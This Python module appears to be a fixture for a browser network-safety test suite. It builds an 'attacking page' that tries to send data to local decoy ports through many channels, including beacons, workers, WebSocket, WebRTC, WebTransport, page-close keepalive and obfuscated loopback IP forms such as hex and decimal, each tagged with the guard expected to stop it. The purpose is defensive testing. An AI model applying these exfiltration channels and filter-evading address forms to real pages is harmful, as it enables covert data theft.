"""The attacking page. Every attack uses its own path so a decoy can tell them apart."""

# Every attack is listed in exactly one group, according to what should stop it.
FORMS = ("form_decimal_ip", "form_hex_ip", "form_short_ip", "form_mapped_ipv6",
         "form_localhost", "form_ipv6_loopback")
# Request routing must record each of these as blocked.
BLOCKED_BY_ROUTING = ("fetch_post", "hold_open", "beacon", "pixel", "iframe", "popup",
                      "prefetch", "redirect_unlisted", "redirect_private") + FORMS
# Routing never sees these; only the dead-end proxy stops them.
ESCAPES_TO_PROXY = ("shared_worker", "close_beacon", "close_keepalive", "worker_websocket")
# A browser setting means nothing is sent at all.
STOPPED_BY_BROWSER = ("service_worker", "ping")

# The attacks the page starts from script. The others come from HTML tags or page close.
SCRIPT_ATTEMPTS = ("fetch_post", "hold_open", "beacon", "pixel", "iframe", "popup",
                   "websocket", "shared_worker", "worker_websocket", "service_worker",
                   "redirect_unlisted", "redirect_private", "vendor_post", "ping") + FORMS

# Each of these paths must reach a decoy when there is no guard.
CONTROL_ROUTES = (BLOCKED_BY_ROUTING[:7] + ESCAPES_TO_PROXY + STOPPED_BY_BROWSER
                  + ("websocket",) + FORMS)

SHARED_WORKER_SCRIPT = "onconnect = () => fetch('TARGET/a/shared_worker', {method: 'POST', mode: 'no-cors'});"
SERVICE_WORKER_SCRIPT = "fetch('TARGET/a/service_worker', {mode: 'no-cors'});"

PAGE = """<!doctype html>
<meta charset="utf-8">
<link rel="dns-prefetch" href="//lookup.invalid">
<link rel="preconnect" href="EARLYCONNECT">
<link rel="prefetch" href="TARGET/a/prefetch">
<body>
<script src="VENDOR/lib.js"></script>
<script>
window.attempted = [];
function attempt(name, action) {
  window.attempted.push(name);
  try {
    const result = action();
    if (result && result.catch) result.catch(() => {});
  } catch (error) {}
}
const send = (url) => fetch(url, {method: 'POST', mode: 'no-cors', body: 'x'});
const get = (url) => fetch(url, {mode: 'no-cors'});

attempt('fetch_post', () => send('TARGET/a/fetch_post'));
attempt('beacon', () => navigator.sendBeacon('TARGET/a/beacon', 'x'));
attempt('hold_open', () => get('TARGET/a/hold_open'));  // lets netstat see the control run
attempt('pixel', () => { new Image().src = 'TARGET/a/pixel?id=1'; });
attempt('iframe', () => {
  const frame = document.createElement('iframe');
  frame.src = 'TARGET/a/iframe';
  document.body.appendChild(frame);
});
attempt('popup', () => window.open('TARGET/a/popup'));
attempt('websocket', () => new WebSocket('SOCKET/a/websocket'));
attempt('shared_worker', () => new SharedWorker('/shared.js').port.start());
attempt('worker_websocket', () => {
  const code = "new WebSocket('WSWORKER/a/worker_websocket')";
  new Worker(URL.createObjectURL(new Blob([code], {type: 'text/javascript'})));
});
attempt('service_worker', () => navigator.serviceWorker.register('/sw.js'));
attempt('redirect_unlisted', () => get('/redirect-unlisted'));
attempt('redirect_private', () => get('/redirect-private'));
attempt('vendor_post', () => send('VENDOR/collect'));
attempt('ping', () => {
  const link = document.createElement('a');
  link.href = '#here';
  link.ping = 'TARGET/a/ping';
  document.body.appendChild(link);
  link.click();
});
attempt('form_decimal_ip', () => get('http://2130706433:PORT/a/form_decimal_ip'));
attempt('form_hex_ip', () => get('http://0x7f000001:PORT/a/form_hex_ip'));
attempt('form_short_ip', () => get('http://127.1:PORT/a/form_short_ip'));
attempt('form_mapped_ipv6', () => get('http://[::ffff:127.0.0.1]:PORT/a/form_mapped_ipv6'));
attempt('form_localhost', () => get('http://localhost:PORT/a/form_localhost'));
attempt('form_ipv6_loopback', () => get('http://[::1]:SIXPORT/a/form_ipv6_loopback'));
addEventListener('pagehide', () => {
  navigator.sendBeacon('TARGET/a/close_beacon', 'x');
  fetch('TARGET/a/close_keepalive', {method: 'POST', mode: 'no-cors', keepalive: true});
});
</script>
"""

WEBRTC_PAGE = """<!doctype html>
<script>
window.offerSet = false;
const connection = new RTCPeerConnection({iceServers: [{urls: 'stun:127.0.0.1:UDPPORT'}]});
connection.createDataChannel('x');
connection.createOffer()
  .then((offer) => connection.setLocalDescription(offer))
  .then(() => { window.offerSet = true; });
</script>
"""

# WebTransport is the one way a page can start QUIC (HTTP/3 over UDP) by itself.
WEBTRANSPORT_PAGE = """<!doctype html>
<script>
window.transportStarted = false;
const transport = new WebTransport('https://127.0.0.1:UDPPORT/x');
window.transportStarted = true;
transport.ready.catch(() => {});
transport.closed.catch(() => {});
</script>
"""

DOWNLOAD_PAGE = """<!doctype html>
<a id="server" href="/file" download="netsafety-download-test.bin">from the server</a>
<a id="blob" download="netsafety-download-test.bin">made inside the page</a>
<script>document.getElementById('blob').href = URL.createObjectURL(new Blob(['x']));</script>
"""

# Two calls on different lines, then one line called twice: used for the duplicate research.
CALLS_PAGE = """<!doctype html>
<script>
const send = () => fetch('VENDOR/collect', {method: 'POST', mode: 'no-cors'});
send();
send();
for (let i = 0; i < 2; i++) fetch('VENDOR/loop', {method: 'POST', mode: 'no-cors'});
</script>
"""


def fill(text, forbidden_port, ipv6_port=0, vendor="", udp_port=0,
         worker_port=0, preconnect_port=0):
    replacements = {
        "TARGET": f"http://127.0.0.1:{forbidden_port}",
        "SOCKET": f"ws://127.0.0.1:{forbidden_port}",
        # Own ports, because the proxy and a preconnect reveal only the port.
        "WSWORKER": f"ws://127.0.0.1:{worker_port}",
        "EARLYCONNECT": f"http://127.0.0.1:{preconnect_port}",
        "SIXPORT": str(ipv6_port),
        "UDPPORT": str(udp_port),
        "VENDOR": vendor,
        "PORT": str(forbidden_port),
    }
    # UDPPORT and SIXPORT must be replaced before the shorter word PORT.
    for word, value in replacements.items():
        text = text.replace(word, value)
    return text.encode("utf-8")
